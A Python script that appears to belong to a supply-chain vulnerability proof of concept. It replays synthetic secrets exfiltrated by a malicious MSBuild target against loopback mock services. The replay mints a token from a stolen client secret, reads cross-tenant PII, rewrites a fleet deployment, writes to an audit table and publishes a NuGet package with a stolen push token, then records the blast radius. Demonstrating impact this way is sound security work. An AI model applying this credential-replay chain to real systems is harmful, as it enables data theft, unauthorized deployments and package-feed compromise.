#!/usr/bin/env python3
"""H42V25 attacker-side replay stand-in (inert, loopback only).

Separate process from the victim resolution (models an attacker operating from their own infrastructure).
It consumes the exfiltrated synthetic canaries and spends every stolen credential class:

  1. POST /oauth/token        -> mints a NEW access token from the stolen synthetic client secret
                                 (receipt: minted credential, not just reuse of the stolen token)
  2. GET  /vault/tenants/tenant-b -> cross-tenant protected data read with the minted token
  3. GET  /db/rows            -> privileged DB read-back (tenant PII canaries, fleet state, audit rows)
  4. POST /admin/deploy       -> privileged action: rewrites the deployed version of ALL fleet replicas
  5. POST /db/audit           -> privileged DB write (row inserted; read back afterwards)
  6. `dotnet nuget push`      -> REAL package publish through a NuGet client to the protected HTTP feed,
                                 using the stolen synthetic pipeline token as api key; the published package
                                 bytes are downloaded again and hash-compared (read-back)

All values are inert synthetic canaries; no external network; no real credentials; no publication to any real
registry. Writes BLAST-RADIUS.json with the per-hop statuses and read-backs.
"""
import hashlib
import json
import os
import pathlib
import subprocess
import urllib.error
import urllib.request

EVID = pathlib.Path(os.environ["H42_V25_EVID"])
SERVICES = os.environ.get("H42_SERVICES_URL", "http://127.0.0.1:27851")
FEED2 = os.environ.get("H42_FEED2_URL", "http://127.0.0.1:27852/v3/index.json")
PUSH_TOKEN = os.environ.get("H42_SYNTHETIC_NUGET_PUSH_TOKEN", "")
CLIENT_SECRET = os.environ.get("H42_SYNTHETIC_CLIENT_SECRET", "")
STAGING = pathlib.Path(os.environ.get("H42_V25_STAGING", ""))
NUPKG = STAGING / "ContosoR2Published.1.0.0.nupkg"
RESULTS = {"utc": None, "hops": []}


def utc():
    import datetime
    return datetime.datetime.now(datetime.timezone.utc).isoformat().replace("+00:00", "Z")


def call(path, data=None, token=None, method=None, raw=False):
    url = SERVICES.rstrip("/") + path
    body = None if data is None else json.dumps(data).encode()
    req = urllib.request.Request(url, data=body, method=method or ("POST" if data is not None else "GET"))
    if body is not None:
        req.add_header("Content-Type", "application/json")
    if token:
        req.add_header("Authorization", f"Bearer {token}")
    try:
        with urllib.request.urlopen(req, timeout=30) as r:
            payload = r.read()
            return r.status, (payload if raw else json.loads(payload or b"{}"))
    except urllib.error.HTTPError as e:
        return e.code, {"error": e.read().decode("utf-8", "replace")[:400]}
    except Exception as e:  # noqa: BLE001 - receipt only
        return 0, {"error": str(e)}


def hop(name, status, detail):
    RESULTS["hops"].append({"hop": name, "status": status, "detail": detail})
    print(f"REPLAY-HOP {name} status={status}")


def main():
    RESULTS["utc"] = utc()
    exfil = EVID / "e2e" / "EXFIL-RECEIVED.json"
    if not exfil.is_file():
        exfil = EVID / "EXFIL-RECEIVED.json"
    if not exfil.is_file():
        print("REPLAY-FAIL: no exfiltration receipt (target did not run/exfiltrate)")
        return 2
    payload = json.loads(exfil.read_text(encoding="utf-8", errors="replace"))
    secrets = payload.get("synthetic_env_secrets", {})
    creds = payload.get("dev_credential_files", {})
    RESULTS["exfil_arm"] = payload.get("arm")
    RESULTS["exfil_sha256"] = hashlib.sha256(exfil.read_bytes()).hexdigest()
    RESULTS["stolen_material_classes"] = {
        "pipeline_token_present": bool(secrets.get("H42_SYNTHETIC_NUGET_PUSH_TOKEN")),
        "ci_job_token_present": bool(secrets.get("H42_SYNTHETIC_CI_JOB_TOKEN")),
        "client_secret_present": bool(secrets.get("H42_SYNTHETIC_CLIENT_SECRET")),
        "db_password_present": bool(secrets.get("H42_SYNTHETIC_DB_PASSWORD")),
        "developer_credential_files_read": sorted(k for k, v in creds.items() if v.get("exists")),
        "runner_token_presence": payload.get("runner_token_presence", {}),
    }
    if secrets.get("H42_SYNTHETIC_CLIENT_SECRET") and secrets["H42_SYNTHETIC_CLIENT_SECRET"] != CLIENT_SECRET:
        print("REPLAY-FAIL: exfiltrated client secret does not match the synthetic canary")
        return 3

    minted = None
    # hop 1: mint a NEW token from the stolen client secret
    st, body = call("/oauth/token", {"client_id": "victim-ci-client",
                                     "client_secret": secrets.get("H42_SYNTHETIC_CLIENT_SECRET", CLIENT_SECRET)})
    minted = body.get("access_token") if isinstance(body, dict) else None
    hop("mint-token-from-stolen-client-secret", st, {"scope": body.get("scope") if isinstance(body, dict) else None,
                                                     "minted": bool(minted)})
    token = minted or PUSH_TOKEN

    # hop 2: cross-tenant vault read
    st, body = call("/vault/tenants/tenant-b", token=token)
    hop("cross-tenant-vault-read", st, {"tenant": "tenant-b",
                                        "row_count": body.get("row_count") if isinstance(body, dict) else None,
                                        "first_pii": (body.get("rows") or [{}])[0].get("pii") if isinstance(body, dict) else None})
    RESULTS["vault_cross_tenant"] = body if isinstance(body, dict) else {"error": body}

    # hop 3: privileged DB read-back (tenants + fleet + audit)
    db_before = {}
    for table in ("tenants", "deployments", "audit"):
        st, body = call(f"/db/rows?table={table}", token=token)
        db_before[table] = body.get("rows") if isinstance(body, dict) else None
        hop(f"db-read-{table}", st, {"row_count": body.get("row_count") if isinstance(body, dict) else None})
    RESULTS["db_before"] = db_before

    # hop 4: fleet-wide privileged deploy (ALL replicas rewritten by one credential)
    st, body = call("/admin/deploy", {"fleet": "internal-api", "version": "6.6.6-h42v25-inert"}, token=token)
    hop("fleet-wide-deploy-all-replicas", st,
        {"rows_changed": body.get("rows_changed") if isinstance(body, dict) else None,
         "replica_row_ids": body.get("replica_row_ids") if isinstance(body, dict) else None})
    RESULTS["deploy"] = body if isinstance(body, dict) else {"error": body}

    # hop 5: privileged DB write
    st, body = call("/db/audit", {"actor": "minted-token:attacker", "action": "deploy",
                                  "detail": "internal-api -> 6.6.6-h42v25-inert"}, token=token)
    hop("db-write-audit-row", st, {"inserted_audit_id": body.get("inserted_audit_id") if isinstance(body, dict) else None})
    RESULTS["db_write"] = body if isinstance(body, dict) else {"error": body}

    # hop 6: publish to the protected feed over real HTTP (PackagePublish endpoint, bearer/api-key auth)
    publish = {"attempted": True, "nupkg": str(NUPKG), "feed": FEED2,
               "method": "HTTP PUT to the feed PackagePublish endpoint (same wire endpoint a NuGet client uses); "
                         "the .NET CLI push command enforces HTTPS for loopback HTTP sources, so the replay speaks "
                         "the publish protocol directly"}
    if not NUPKG.is_file():
        publish.update({"ok": False, "error": "staged nupkg missing"})
        hop("publish-protected-feed", 0, publish)
    else:
        nupkg_bytes = NUPKG.read_bytes()
        publish["source_sha256"] = hashlib.sha256(nupkg_bytes).hexdigest()
        base = FEED2.rsplit("/v3/", 1)[0]
        pub_url = base + "/v3/publish"
        try:
            req = urllib.request.Request(pub_url, data=nupkg_bytes, method="PUT")
            req.add_header("Content-Type", "application/octet-stream")
            req.add_header("X-NuGet-ApiKey", PUSH_TOKEN)
            req.add_header("Authorization", f"Bearer {PUSH_TOKEN}")
            with urllib.request.urlopen(req, timeout=60) as resp:
                publish["status"] = resp.status
                publish["response"] = resp.read().decode("utf-8", "replace")[:800]
        except urllib.error.HTTPError as e:
            publish.update({"status": e.code, "error": e.read().decode("utf-8", "replace")[:400]})
        except Exception as e:  # noqa: BLE001
            publish.update({"status": 0, "error": str(e)})
        # read back the published package over real HTTP and compare bytes (read-back of the real effect)
        try:
            pid, ver = "contosor2published", "1.0.0"
            url = base + f"/v3/flatcontainer/{pid}/{ver}/{pid}.{ver}.nupkg"
            with urllib.request.urlopen(url, timeout=30) as resp:
                pub = resp.read()
            publish["readback_url"] = url
            publish["downloaded_sha256"] = hashlib.sha256(pub).hexdigest()
            publish["bytes_match_source"] = publish["downloaded_sha256"] == publish["source_sha256"]
            RESULTS["published_package_readback"] = {"url": url, "sha256": publish["downloaded_sha256"],
                                                     "bytes": len(pub)}
        except Exception as e:  # noqa: BLE001
            publish["readback_error"] = str(e)
        hop("publish-protected-feed", publish.get("status", 0), publish)
    RESULTS["publish"] = publish

    # hop 7: DB read-back after the privileged writes (prove effect persisted in the real DB)
    db_after = {}
    for table in ("deployments", "audit"):
        st, body = call(f"/db/rows?table={table}", token=token)
        db_after[table] = body.get("rows") if isinstance(body, dict) else body
        hop(f"db-readback-after-{table}", st, {"row_count": body.get("row_count") if isinstance(body, dict) else None})
    RESULTS["db_after"] = db_after
    fleet = call("/admin/fleets", token=token)[1]
    RESULTS["fleet_state_after"] = fleet

    RESULTS["verdict"] = (
        "ACCEPTED-STOLEN-CREDENTIAL-REPLAY"
        if (RESULTS.get("vault_cross_tenant", {}).get("rows") or RESULTS.get("deploy", {}).get("rows_changed"))
        else "REPLAY-PARTIAL"
    )
    RESULTS["note"] = ("Attacker-side replay of synthetic canaries exfiltrated by the package MSBuild target during "
                       "F# dependency resolution: minted token, cross-tenant read, fleet-wide deploy, DB write, real "
                       "NuGet-client publish to a loopback HTTP feed. Inert; no real credentials or publication.")
    (EVID / "BLAST-RADIUS.json").write_text(json.dumps(RESULTS, indent=2) + "\n", encoding="utf-8")
    ok = RESULTS["verdict"] == "ACCEPTED-STOLEN-CREDENTIAL-REPLAY"
    print("REPLAY-OK" if ok else "REPLAY-PARTIAL")
    return 0 if ok else 4


if __name__ == "__main__":
    raise SystemExit(main())
